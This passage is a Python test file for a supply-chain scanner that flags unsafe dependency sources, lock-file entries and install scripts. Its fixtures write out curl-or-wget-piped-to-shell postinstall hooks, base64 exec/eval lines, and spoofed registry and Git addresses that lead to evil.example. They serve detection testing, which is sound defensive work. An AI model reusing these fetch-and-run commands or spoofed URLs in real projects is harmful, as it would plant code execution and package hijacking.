            (needs("^1.0.0"), "package.json", 3), ({"Pipfile": '[packages]\na = "*"\n'}, "Pipfile", 1), ({"pyproject.toml": '[project]\nname = "b"\ndependencies = ["a"]\n'}, "pyproject.toml", 3),
            ({"composer.json": '{"type": "project",\n"require": {"php": ">=8", "a/b": "^1"}}'}, "composer.json", 2), ({"Cargo.toml": '[package]\nname = "b"\n[dependencies]\na = "1"\n', "src/main.rs": ""}, "Cargo.toml", 3),
        ],
        [
            needs("^1.0.0") | {"bun.lockb": "a"}, {"a/package.json": needs("^1.0.0")["package.json"], "yarn.lock": "# yarn lockfile v1\n"}, needs("^1.0.0", exports="./a.js", private=False), {"package.json": '{"private": true}'},
            {"examples/a/package.json": needs("^1.0.0")["package.json"]}, {"pyproject.toml": '[build-system]\nrequires = []\n[project]\nname = "b"\ndependencies = ["a"]\n'}, {"pyproject.toml": '[project]\nname = "b"\ndependencies = ["a"]\n', "uv.lock": ""},
            {"pyproject.toml": '[project]\nname = "b"\ndependencies = ["a"]\n', "requirements.txt": "a==1\n"}, {"composer.json": '{"type": "library", "require": {"a/b": "^1"}}'}, {"composer.json": '{"type": "project", "require": {"php": ">=8"}}'},
            {"Cargo.toml": '[package]\nname = "b"\n[dependencies]\na = "1"\n', "src/lib.rs": ""},
        ],
    ),
}  # fmt: skip


class SupplyChainTest(unittest.TestCase):
    def scan(self, files, reader=None):
        return scan_supplychain(temp_repo(self, files), reader)

    def scan_each(self, cases):
        """The results of each case, all scanned as folders of one repository: making a repository takes far longer than a scan."""
        result = self.scan({f"case{i}/{name}": text for i, files in enumerate(cases) for name, text in files.items()})
        parts = [{"findings": [], "skipped": []} for _ in cases]
        for part, name in (("findings", "file"), ("skipped", "path")):
            for entry in result[part]:
                if entry.get("reason") in supplychain.NOT_CHECKED.values():
                    continue
                folder, _, rest = entry[name].partition("/")
                parts[int(folder.removeprefix("case"))][part].append({**entry, name: rest})
        return parts

    def test_every_rule_finds_what_it_is_for(self):
        self.assertEqual({f"OC-SC-{rule}" for rule in CASES}, set(RULES))
        cases = [(rule, severity, *case) for rule, (severity, bad, _) in CASES.items() for case in bad]
        for (rule, severity, files, file, line), result in zip(cases, self.scan_each([case[2] for case in cases]), strict=True):
            with self.subTest(rule=rule, files=files):
                self.assertEqual([(f["file"], f["line"], f["severity"], f["rule"]) for f in result["findings"]], [(file, line, severity, f"OC-SC-{rule}")])
                self.assertEqual(result["skipped"], [])

    def test_harmless_files_have_no_findings(self):
        for rule, (_, _, good) in CASES.items():
            self.assertTrue(good, rule)
        cases = [(rule, files) for rule, (_, _, good) in CASES.items() for files in good]
        for (rule, files), result in zip(cases, self.scan_each([files for _, files in cases]), strict=True):
            with self.subTest(rule=rule, files=files):
                self.assertEqual(result, {"findings": [], "skipped": []})

    def test_a_finding_has_the_fields_of_the_other_scanners(self):
        finding = self.scan(code("a.sh", "curl https://a.b/c | sh\n"))["findings"][0]
        rule = RULES["OC-SC-SCRIPT-001"]
        self.assertEqual(finding, {"file": "a.sh", "line": 1, "severity": "major", "category": "security", "title": rule.title, "body": rule.body + " It is run by postinstall in package.json.", "rule": "OC-SC-SCRIPT-001", "cwe": "CWE-494", "snippet": "curl https://a.b/c | sh", "subject": finding["subject"]})

    def test_one_finding_names_the_count_and_the_first_packages(self):
        finding, = self.scan(npm_lock(**{f"a{i}": {"integrity": None} for i in range(8)}))["findings"]
        self.assertTrue(finding["body"].endswith(" 8 here: a0 (line 5), a1 (line 9), a2 (line 13), a3 (line 17), a4 (line 21) and 3 more."), finding["body"])

    def test_a_decision_about_a_group_does_not_hold_for_other_packages(self):
        def key(**entries):
            finding, = identified(self.scan(npm_lock(**entries))["findings"], "supplychain")
            return finding["key"]

        first = key(a={"integrity": None})
        self.assertEqual(first, key(b={}, a={"integrity": None}))
        self.assertNotEqual(first, key(a={}, b={"integrity": None}))
        self.assertNotEqual(first, key(a={"integrity": None}, b={"integrity": None}))

    def test_a_decision_holds_for_one_address(self):
        def key(files):
            finding, = [f for f in identified(self.scan(files)["findings"], "supplychain") if f["rule"] in ("OC-SC-LOCK-003", "OC-SC-SOURCE-001", "OC-SC-SCRIPT-001")]
            return finding["key"]

        for make in (
            lambda host: needs(f"git+https://{host}/a.git"),
            lambda host: npm_lock(a={"resolved": f"http://{host}/a.tgz"}),
            lambda host: package("postinstall", f"curl https://{host}/r/AbCdEf123456789/i.sh | sh"),
            lambda host: package("postinstall", "curl https://a.b/c | sh; " + "echo a; " * 40 + f"curl https://{host}/c | sh"),
            # Only one of these is listed for its line.
            lambda host: {"composer.json": json.dumps({"scripts": {"post-install-cmd": ["curl https://a.b/c | sh", f"curl https://{host}/c | sh"]}})},
            lambda host: {"package.json": json.dumps({"scripts": {"preinstall": "bash <(curl -s https://a.b/c)", "postinstall": f"wget -qO- https://{host}/c | node"}})},
            lambda host: code("a.sh", f"curl \\\n  https://{host}/c | sh\n"),
        ):
            with self.subTest(make("good.example")):
                self.assertEqual(key(make("good.example")), key(make("good.example")))
                self.assertNotEqual(key(make("good.example")), key(make("evil.example")))
        # An ordinary update adds and removes packages with scripts.
        first, second = (identified(self.scan(npm_lock(**entries))["findings"], "supplychain")[0]["key"] for entries in ({"a": {"hasInstallScript": True}}, {"a": {}, "b": {"hasInstallScript": True}}))
        self.assertEqual(first, second)

    def test_a_password_is_not_part_of_a_subject(self):
        def subject(secret):
            files = [package("postinstall", text) for text in (
                f"curl https://user:{secret}@a.b/c | sh", f"curl -u me:{secret} https://a.b/c | sh", f"curl -H 'X-Api-Key: {secret}' https://a.b/c | sh", f"wget --password={secret} -qO- https://a.b/c | sh", f"PASSWORD='{secret}' curl https://a.b/c | sh")]
            files += [{"requirements.txt": f"--extra-index-url https://user:{secret}@a.b/simple\na==1\n"}, npm_lock(a={"resolved": f"http://user:{secret}@a.b/a.tgz"})]
            return [[f["subject"] for f in result["findings"]] for result in self.scan_each(files)]

        first = subject("Sup3rS3cret99")
        self.assertEqual(first, subject("0ther"))
        self.assertTrue(all(first))

    # The entry of a package that package.json asks for by a version. Only what can be read in one way, and fits, has no finding.
    REGISTRY = "https://registry.npmjs.org/"
    ODD = [
        "https://evil.example\\@registry.npmjs.org/a/-/a-1.0.0.tgz", f"{REGISTRY}evil/-/foo/a/-/../../../evil-1.0.0.tgz", f"{REGISTRY}evil/-/foo/a/-/a-1.0.0.tgz", f"{REGISTRY}evil\\-\\evil-1.0.0.tgz", f"{REGISTRY}evil//-/evil-1.0.0.tgz", f"{REGISTRY}evil/-/evil-1.0.0.TGZ",
        f"{REGISTRY}evil/-/%2e/evil-1.0.0.tgz", f"{REGISTRY}evil/-/%2e%2E/evil-1.0.0.tgz", f"{REGISTRY}evil/-/%5cevil-1.0.0.tgz", f"{REGISTRY}evil/-/%0aevil-1.0.0.tgz", f"{REGISTRY}a/-/%252e%252e/a-1.0.0.tgz", f"{REGISTRY}evil/./-/evil-1.0.0.tgz", f"{REGISTRY}evil/-/evil-1.0.0.tgz/", f"{REGISTRY}a/{COMMIT}/a.tgz",
        f"{REGISTRY}evil/-/evil-1.0.0.tgz?/a/-/a-1.0.0.tgz", "https://registry.npmjs.org./evil/-/evil-1.0.0.tgz", "https://registry.npmjs.org@evil.example/a/-/a-1.0.0.tgz", "HTTPS://evil.example/a/-/a-1.0.0.tgz", "https:/evil.example/a.tgz", "https:evil.example/a.tgz", "https:\\\\evil.example\\a.tgz", "//evil.example/a.tgz", "ftp://evil.example/a.tgz",
        f"evil/a#{COMMIT}", f"ssh://git@evil.example/a#{COMMIT}", f"git+https://evil.example\\@github.com/good/tool.git#{COMMIT}", f"git+https://evil.example?@github.com/good/tool.git#{COMMIT}", f"git+https://github.com/good/tool/../../evil/a.git#{COMMIT}", f"git+file:///tmp/a#{COMMIT}", f"https://codeload.github.com/evil/a/tar.gz/{COMMIT}",
        "file:vendor/e.tgz", "file:../e", "link:vendor", "packages/evil",
    ]  # fmt: skip

    def test_what_is_not_accepted_in_a_lock_file_is_reported(self):
        manifest = {"package.json": json.dumps({"private": True, "workspaces": ["packages/*"], "dependencies": {"a": "^1", "tool": "good/tool", "t": "file:vendor/tool.tgz"}})}
        others = {"b": {}, "c": {}}
        resolutions = [f"a@{url}" for url in self.ODD] + ["a@patch:evil@npm%3A1.0.0#./p.patch", "a@patch:a@https%3A%2F%2Fevil.example%2Fa.tgz#./p.patch", "a@npm:0.9.0", "a@patch:a@npm%3A0.9.0#./p.patch", "a@workspace:evil", "a@portal:../evil", "a@exec:./gen.js", f"a@npm:1.0.0::__archiveUrl={'https%3A%2F%2Fregistry.npmjs.org%2Fevil%2F%2F-%2Fevil-1.0.0.tgz'}"]
        locks = [npm_lock(a={"resolved": url}, **others) for url in self.ODD] + [npm_lock(a={"resolved": url, flag: True}, **others) for url in self.ODD for flag in ("inBundle", "link")]
        locks += [{"package-lock.json": json.dumps({"lockfileVersion": 1, "dependencies": {"a": {"version": url, "integrity": SHA512}}})} for url in self.ODD]
        locks += [yarn("a@^1", f'resolved "{url}"', f"integrity {SHA512}") for url in self.ODD if "%0a" not in url]
        locks += [pnpm("a@1.0.0", f"integrity: {SHA512}, tarball: '{url}'") for url in self.ODD] + [pnpm("a@1.0.0", "directory: ../evil, type: directory")]
        locks += [{"yarn.lock": f"__metadata:\n  version: 8\n'a@npm:^1':\n  version: 1.0.0\n  resolution: '{resolution}'\n  checksum: 10c0/00\n"} for resolution in resolutions]
        for lock, result in zip(locks, self.scan_each([manifest | lock for lock in locks]), strict=True):
            with self.subTest(lock):
                self.assertTrue({f["rule"][6:] for f in result["findings"]} & {"SOURCE-008", "LOCK-005", "SOURCE-003"}, result)

    def test_honest_projects_have_no_such_finding(self):
        def npm(spec, resolved, files=None, section="dependencies", **more):
            return {"package.json": json.dumps({"private": True, section: {"tool": spec}})} | npm_lock(a={}, b={}, tool={"resolved": resolved, **more}) | (files or {})

        github = f"git+ssh://git@github.com/Me/Tool.git#{COMMIT}"
        cases = [npm(spec, github) for spec in (
            "github:me/tool", "me/tool", "me/tool#v1", "git+https://github.com/me/tool.git#main", "https://github.com/me/tool", "https://github.com/me/tool.git", "https://www.github.com/me/tool.git", "https://www.github.com/me/tool", "git@github.com:me/tool.git", "git+ssh://git@github.com/me/tool",
            "git://github.com/me/tool.git#semver:^1", "me/tool#semver:^1.0", "git+ssh://git@github.com:me/tool.git", "ssh://git@github.com/me/tool.git", "https://user:tok@github.com/me/tool.git")]  # fmt: skip
        cases += [npm(spec, f"git+ssh://git@{place}#{COMMIT}") for spec, place in (
            ("gitlab:g/tool", "gitlab.com/g/tool.git"), ("git+https://gitlab.com/g/s/tool.git", "gitlab.com/g/s/tool.git"), ("bitbucket:me/tool", "bitbucket.org/me/tool.git"), ("gist:11081aaa281", "gist.github.com/11081aaa281.git"),
            ("git+ssh://git@git.a.b:2222/g/tool.git#v1", "git.a.b:2222/g/tool.git"), ("git+https://git.a.b:443/g/tool.git", "git.a.b/g/tool.git"))]  # fmt: skip
        corp = "https://npm.a.b/"
        cases += [
            npm("github:me/tool", github, section="peerDependencies"),
            *(npm(url, url) for url in ("https://github.com/me/tool/tarball/main", "https://github.com/me/tool/archive/refs/tags/v1.tar.gz", "https://cdn.a.b/xlsx-0.20.3/xlsx-0.20.3.tgz", "https://pkg.pr.new/tool@123")),
            npm(f"https://github.com/me/tool/archive/{COMMIT}.tar.gz", f"https://codeload.github.com/me/tool/tar.gz/{COMMIT}"),
            npm("file:vendor/tool.tgz", "file:vendor/tool.tgz"), npm("../tool", "../tool", link=True), npm("npm:@jsr/std__path@1", "https://npm.jsr.io/~/11/@jsr/std__path/1.0.0.tgz", name="@jsr/std__path"),
            npm("^1", "https://registry.npmjs.org:443/tool/-/tool-1.0.0.tgz"), npm("^1", npm_url("tool"), version="1.0.0+b1"),
            {f"app/{name}": text for name, text in npm("file:../lib", "../lib", link=True).items()},
            # Members of a workspace, one with a dependency from Git and one below a folder of tests.
            {"package.json": '{"workspaces": ["packages/*"]}', "packages/p/package.json": needs("me/tool", "tool")["package.json"]} | npm_lock(p={"resolved": "packages/p", "link": True, "integrity": None}, tool={"resolved": github}),
            {"tests/x/package.json": '{"workspaces": ["p"]}', "tests/x/p/package.json": "{}", "tests/x/package-lock.json": npm_lock(p={"resolved": "p", "link": True})["package-lock.json"]},
            # Registries of a company, also with a form of their own.
            {".npmrc": f"@corp:registry={corp}\n"} | npm_lock(a={}, **{"@corp/a": {"resolved": f"{corp}@corp/a/-/a-1.0.0.tgz"}}), npm_lock(**{name: {"resolved": f"{corp}artifactory/api/npm/npm/{name}/-/{name}-1.0.0.tgz"} for name in ("a", "b", "c")}),
            npm_lock(**{"@me/a": {"resolved": f"https://npm.pkg.github.com/download/@me/a/1.0.0/{COMMIT * 2}"[:-16]}}),
            npm_lock(npm={"bundleDependencies": ["z"]}, **{"npm/node_modules/z": {"resolved": None, "integrity": None, "inBundle": True}}),
            {"package.json": json.dumps({"dependencies": {"tool": "me/tool", "r-16": "npm:r@16"}}), "package-lock.json": json.dumps({"lockfileVersion": 1, "dependencies": {"tool": {"version": f"github:me/tool#{COMMIT}", "from": "github:me/tool"}, "r-16": {"version": "npm:r@16.0.0", "resolved": npm_url("r", "16.0.0"), "integrity": SHA512}}})},
            *({"package.json": json.dumps({"workspaces": ["packages/*"], "dependencies": {"a": spec}}), "packages/a/package.json": "{}"} | berry(resolution, "checksum: 10c0/00") for spec, resolution in (
                ("workspace:*", "a@workspace:packages/a"), ("portal:./p", "a@portal:./p::locator=x%40workspace%3A."), ("link:./l", "a@link:./l::locator=x%40workspace%3A."), ("file:./f", "a@file:./f#./f::hash=ab&locator=x%40workspace%3A."), ("exec:./g.js", "a@exec:./g.js#./g.js::hash=ab"),
                ("^1", "a@patch:a@npm%3A1.0.0#optional!builtin<compat/a>::version=1.0.0&hash=ab"), ("patch:a@npm%3A1.0.0#~/.yarn/patches/a.patch", "a@patch:a@npm%3A1.0.0#~/.yarn/patches/a.patch::version=1.0.0&hash=ab"), ("me/a", f"a@https://github.com/me/a.git#commit={COMMIT}"), ("git@github.com:me/a.git", f"a@git@github.com:me/a.git#commit={COMMIT}"),
                ("patch:a@me/a#./a.patch", f"a@patch:a@https%3A%2F%2Fgithub.com%2Fme%2Fa.git%23commit={COMMIT}#./a.patch::hash=ab"),
            )),
            needs("github:me/tool", "tool") | {"pnpm-lock.yaml": f"lockfileVersion: '6.0'\npackages:\n  /a@1.0.0(b@1.0.0):\n    resolution: {{integrity: {SHA512}}}\n  github.com/me/tool/{COMMIT}:\n    resolution: {{tarball: https://codeload.github.com/me/tool/tar.gz/{COMMIT}}}\n    name: tool\n"},
            {"pnpm-lock.yaml": f"lockfileVersion: 5.4\npackages:\n  /@a/b/1.0.0_c@2.0.0:\n    resolution: {{integrity: {SHA512}, tarball: https://npm.a.b/@a/b/-/b-1.0.0.tgz}}\n"},
        ]
        for files, result in zip(cases, self.scan_each(cases), strict=True):
            with self.subTest(files):
                self.assertEqual({f["rule"][6:] for f in result["findings"]} & {"SOURCE-001", "SOURCE-003", "SOURCE-008", "LOCK-001", "LOCK-005", "LOCK-006"}, set())
                self.assertEqual(result["skipped"], [])

    def test_a_registry_with_a_form_of_its_own_is_a_notice(self):
        own = {name: {"resolved": f"https://npm.a.b/files/{name}/1.0.0/raw/{i}{COMMIT[:9]}/package"} for i, name in enumerate(("abc", "@a/b", "c", "d"))}
        result = self.scan(npm_lock(**own))
        self.assertEqual(result["findings"], [])
        self.assertIn("4 addresses at npm.a.b could not be checked", result["skipped"][0]["reason"])
        for url in ("https://npm.a.b/files/evil/1.0.0/raw/1a2b3c4d5/package", "https://npm.a.b/evil.tgz"):
            finding, = self.scan(npm_lock(**own, z={"resolved": url}))["findings"]
            self.assertEqual((finding["rule"], "1 here: z " in finding["body"]), ("OC-SC-SOURCE-008", True))
        # Not at the registry of npm, whose form is known, and not for a few.
        for host, number in (("registry.npmjs.org", 4), ("npm.a.b", 2)):
            finding, = self.scan(npm_lock(**{name: {"resolved": f"https://{host}/files/{name}"} for name in ("a", "b", "c", "d")[:number]}))["findings"]
            self.assertIn(f" {number} here: ", finding["body"])

    def test_a_commit_in_the_address_is_no_checksum(self):
        for address in (f"https://a.b/{COMMIT}/lodash-1.0.0.tgz", f"https://a.b/lodash.tgz?{COMMIT}", f"https://codeload.github.com.a.b/a/b/tar.gz/{COMMIT}", f"https://codeload.github.com/a/b/tar.gz/main?{COMMIT}"):
            for files in (npm_lock(b={}, c={}, lodash={"resolved": address, "integrity": None}), yarn("lodash@^1", f'resolved "{address}"'), pnpm("lodash@1.0.0", f"tarball: '{address}'")):
                with self.subTest(files):
                    self.assertIn("OC-SC-LOCK-001", {f["rule"] for f in self.scan(needs("^1", name="lodash") | files)["findings"]})

    def test_an_entry_that_cannot_be_read_hides_no_other(self):
        for files, line in [
            (npm_lock(a={"resolved": npm_url("evil")}, z={"name": 5}), 10),
            (npm_lock(a={"resolved": npm_url("evil")}, z={"resolved": []}), 10),
            ({"package-lock.json": '{"lockfileVersion": 1, "dependencies": {\n"z": 5,\n"a": {"version": "1.0.0", "integrity": "' + SHA512 + '", "resolved": "' + npm_url("evil") + '"}}}'}, 1),
            ({"pnpm-lock.yaml": f"packages:\n  z@1.0.0: 5\n  a@1.0.0:\n    resolution: {{integrity: {SHA512}, tarball: {npm_url('evil')}}}\n"}, 2),
        ]:
            with self.subTest(files):
                result = self.scan(files)
                self.assertEqual([f["rule"] for f in result["findings"]], ["OC-SC-LOCK-005"])
                self.assertEqual(result["skipped"], [{"path": next(iter(files)), "reason": f"1 entry could not be read, the first one on line {line}"}])

    def test_lock_files_that_are_not_checked_are_listed(self):
        files = {"uv.lock": "", "a/poetry.lock": "", "Pipfile.lock": "{}", "composer.lock": "{}", "vendor/a/uv.lock": ""}
        skipped = {entry["path"]: entry["reason"] for entry in self.scan(files)["skipped"]}
        self.assertEqual({path for path, reason in skipped.items() if "not checked" in reason}, {"uv.lock", "a/poetry.lock", "Pipfile.lock", "composer.lock"})

    def test_an_address_in_a_manifest_is_reported_once(self):
        lock = npm_lock(a={"resolved": "https://a.b/c.tgz"}, b={})
        lock["package-lock.json"] = lock["package-lock.json"].replace('"": {}', '"": {"dependencies": {"a": "https://a.b/c.tgz"}}')
        self.assertEqual([(f["file"], f["rule"]) for f in self.scan(needs("https://a.b/c.tgz") | lock)["findings"]], [("package.json", "OC-SC-SOURCE-002")])

    def test_the_ignore_marker(self):
        self.assertEqual(self.scan(code("a.sh", "curl https://a.b/c | sh # openaunt:ignore\n"))["findings"], [])
        self.assertEqual(self.scan({"requirements.txt": "--extra-index-url https://a.b/simple # openaunt:ignore\na==1\n"})["findings"], [])
        # The others of a group stay.
        finding, = self.scan({"requirements.txt": "a==1 --hash=sha256:00\nb==1 # openaunt:ignore\nc==1\n"})["findings"]
        self.assertEqual((finding["line"], finding["body"].endswith(" 1 here: c (line 3).")), (3, True))

    def test_what_the_ignore_marker_suppresses_is_said(self):
        mark = "# openaunt:ignore"
        for files, number in [
            (code("a.sh", f"curl https://a.b/c | sh {mark}\ncurl https://a.b/c | sh\n"), 1),
            # One for each line and rule, also of a group.
            ({"requirements.txt": f"a==1 --hash=sha256:00\nb==1 {mark}\nc==1 {mark}\nd==1\n"}, 2),
            ({"requirements.txt": f"--extra-index-url https://a.b/simple {mark}\na==1 --hash=sha256:00\nb==1 {mark}\n"}, 2),
            (code("a.sh", f"echo a {mark}\n"), 0),
        ]:
            with self.subTest(files):
                notes = [entry for entry in self.scan(files)["skipped"] if "ignore comment" in entry["reason"]]
                self.assertEqual(notes, [{"path": next(name for name in files if name != "package.json"), "reason": f"{number} finding(s) suppressed by an ignore comment"}] if number else [])

    def test_no_text_has_a_secret(self):
        secret = "hunter2hunter2"
        for files in [
            {"requirements.txt": f"--extra-index-url https://user:{secret}@a.b/simple\n--trusted-host a.b\na==1\n"},
            {"requirements.txt": f"--extra-index-url https://a.b/{TOKEN}/simple\na==1\n"},
            {"requirements.txt": f"--extra-index-url https://user:Sup3r,{secret}@a.b/simple\na==1\n"},
            {".npmrc": f"registry=http://user:1#a|b)?{secret}@a.b/\n"},
            package("postinstall", f"curl https://user:12#a){secret}@a.b/c | sh"),
            {"requirements.txt": f"git+https://{secret}@a.b/c.git@main\n"},
            {"requirements.txt": f"https://a.b/c.whl?key={secret}\n"},
            {"pip.conf": f"[global]\nextra-index-url = https://{secret}:@a.b/simple\n"},
            {".npmrc": f"registry=http://user:{secret}@a.b/\n"},
            npm_lock(a={}, b={"resolved": f"http://user:{secret}@a.b/c.tgz"}),
            {"package.json": '{"dependencies": {"a": "https://' + secret + '@a.b/c.tgz"}}'} | LOCK,
            package("postinstall", f"curl https://user:{secret}@a.b/c | sh"),
            code("a.sh", f"curl -u me:{secret} https://a.b/{TOKEN} | sh\n"),
        ]:
            with self.subTest(files=files):
                findings = self.scan(files)["findings"]
                self.assertTrue(findings)
                for word in (secret, TOKEN):
                    self.assertNotIn(word, json.dumps(findings))

    def test_what_is_not_read_is_listed(self):
        result = self.scan({"package.json": "{", "Cargo.lock": "[", "a/package-lock.json": "[]", "setup.py": b"\0", "node_modules/a/package.json": "{}", "vendor/a/composer.json": "{}", "lib/site-packages/a/setup.py": ""})
        self.assertEqual(result["findings"], [])
        self.assertEqual({entry["path"]: entry["reason"] for entry in result["skipped"]}, {"package.json": "malformed", "Cargo.lock": "malformed", "a/package-lock.json": "malformed", "setup.py": "binary", "node_modules/a/package.json": "vendored", "vendor/a/composer.json": "vendored", "lib/site-packages/a/setup.py": "vendored"})

    def test_other_line_ends_in_a_requirements_file(self):
        finding, = self.scan({"requirements.txt": "a==1 --hash=sha256:00\u2028\f\r\nb==1\r\n"})["findings"]
        self.assertEqual((finding["rule"], finding["snippet"]), ("OC-SC-LOCK-004", "b==1"))

    def test_a_file_that_is_too_much_work_is_listed(self):
        with unittest.mock.patch("openaunt.scanners.docstrings.MAX_STEPS", 5):
            self.assertEqual(self.scan(npm_lock(**{f"a{i}": {"integrity": None} for i in range(9)})), {"findings": [], "skipped": [{"path": "package-lock.json", "reason": "too much work to scan"}], "errors": [], "abouts": {}})

    def test_test_code_is_rated_minor(self):
        self.assertEqual([f["severity"] for f in self.scan({"tests/setup.py": "exec(b64decode('YQ=='))\n"})["findings"]], ["minor"])
        # Unless the package manager installs it with the project.
        bad = package("postinstall", "curl https://a.b/c | sh")["package.json"]
        inner = {"packages/a/test/package.json": bad, "examples/b/package.json": bad}
        for more, severities in [
            ({}, ["minor", "minor"]), ({"package.json": '{"workspaces": ["packages/*/test"]}'}, ["minor", "major"]), ({"package.json": '{"workspaces": {"packages": ["./packages/**", "examples/b/"]}}'}, ["major", "major"]),
            ({"pnpm-workspace.yaml": "packages:\n  - 'packages/**'\n  - examples/*\n  - '!**/test/**'\n"}, ["major", "minor"]), ({"packages/package.json": '{"workspaces": ["a/*"]}'}, ["minor", "major"]),
        ]:
            with self.subTest(more):
                self.assertEqual([f["severity"] for f in self.scan(inner | more)["findings"]], severities)
        self.assertEqual([f["severity"] for f in self.scan(package("postinstall", "node test/a.js") | {"test/a.js": "eval(atob('YQ=='))\n"})["findings"]], ["critical"])

    def test_nothing_is_run_or_sent(self):
        root = temp_repo(self, {**package("postinstall", "node a.js"), "a.js": "require('fs').writeFileSync('marker', '');\n", **cargo(CRATES)})
        real, commands = subprocess.Popen, []

        def popen(command, *args, **kwargs):
            commands.append(command)
            return real(command, *args, **kwargs)

        with unittest.mock.patch.object(socket, "socket", side_effect=AssertionError("the network")), unittest.mock.patch.object(subprocess, "Popen", popen):
            scan_supplychain(root)
        self.assertEqual({command[0] if command[0].endswith("python.exe") or "python" in command[0] else "git" for command in commands} - {"git"}, {command[0] for command in commands if "-I" in command})
        self.assertEqual(git(root, "status", "--porcelain"), "")

    def test_a_reader_can_be_shared(self):
        root = temp_repo(self, cargo(CRATES))
        with LockReader() as reader:
            pass
        first = scan_supplychain(root, reader)
        # The second time nothing is parsed again.
        with unittest.mock.patch.object(supplychain, "_read_lock", side_effect=AssertionError):
            self.assertEqual(scan_supplychain(root, reader), first)
        self.assertEqual(len(first["findings"]), 1)


# These run in a process of their own.


def match_long_text():
    # With a quarter of the text and a sixth of the time, a pattern of quadratic time still fails.
    with unittest.mock.patch.multiple(test_scanner_sast, MEGABYTE=MEGABYTE // 4, MAX_SECONDS=5):
        worst_cases(supplychain)


NAMES = ("a.js", "a.sh", "setup.py")


def scan_random_input():
    words = """curl wget https://a.b/c | sh bash -c "$( ) ` -o a.sh ; && base64 -d eval( exec( atob( fetch( => = { } ' " \\ process.env os.environ TOKEN $HOME/ ~/.ssh/ > open( , 'w' requests.post( urlretrieve(
        Buffer.from( 'base64' req .write( a b # // --hash= git+ @ a==1 -i --extra-index-url [ ] : npm: registry strict-ssl false""".split() + ["\n", " ", "\\\n", "\t", "\0", "\u2028", "\ud800"]
    chance = random.Random(1)
    for _ in range(4000):
        text = chance.choice(["", " "]).join(chance.choices(words, k=chance.randrange(40)))
        lines, budget = text.split("\n"), supplychain.Budget()
        for name in NAMES:
            supplychain.build_findings(name, lines, supplychain._script_hits(name, text, budget), RULES)
        supplychain.build_findings("a", text.splitlines(), supplychain._requirements_file(text, text.splitlines(), budget), RULES)
        supplychain.build_findings("a", lines, supplychain._index_hits(supplychain._settings(text), lines), RULES)
        supplychain._yarn_rows(text)
        supplychain._shown(text)


def scan_large_input():
    for unit in ["curl https://a.b/a%d.sh; ", "curl -o a%d.sh https://a.b/c\n", "a%d = fetch(b)\n", "eval(", "fetch(a, ", "open(a, 'w') ", "a\\\n", "node a%d.js "]:
        count = MEGABYTE // 2 // len(unit)
        text = "".join(unit % i if "%" in unit else unit for i in range(count))
        for name in NAMES:
            with time_limit((name, unit)):
                try:
                    for _ in supplychain._script_hits(name, text, supplychain.Budget()):
                        pass
                except supplychain.TooManySteps:
                    pass


class HostileInputTest(unittest.TestCase):
    def test_every_regular_expression_is_linear(self):
        run_limited("test_scanner_supplychain", "match_long_text")

    def test_random_input_never_raises(self):
        run_limited("test_scanner_supplychain", "scan_random_input")

    def test_large_input_takes_a_limited_time(self):
        run_limited("test_scanner_supplychain", "scan_large_input")


if __name__ == "__main__":
    unittest.main()
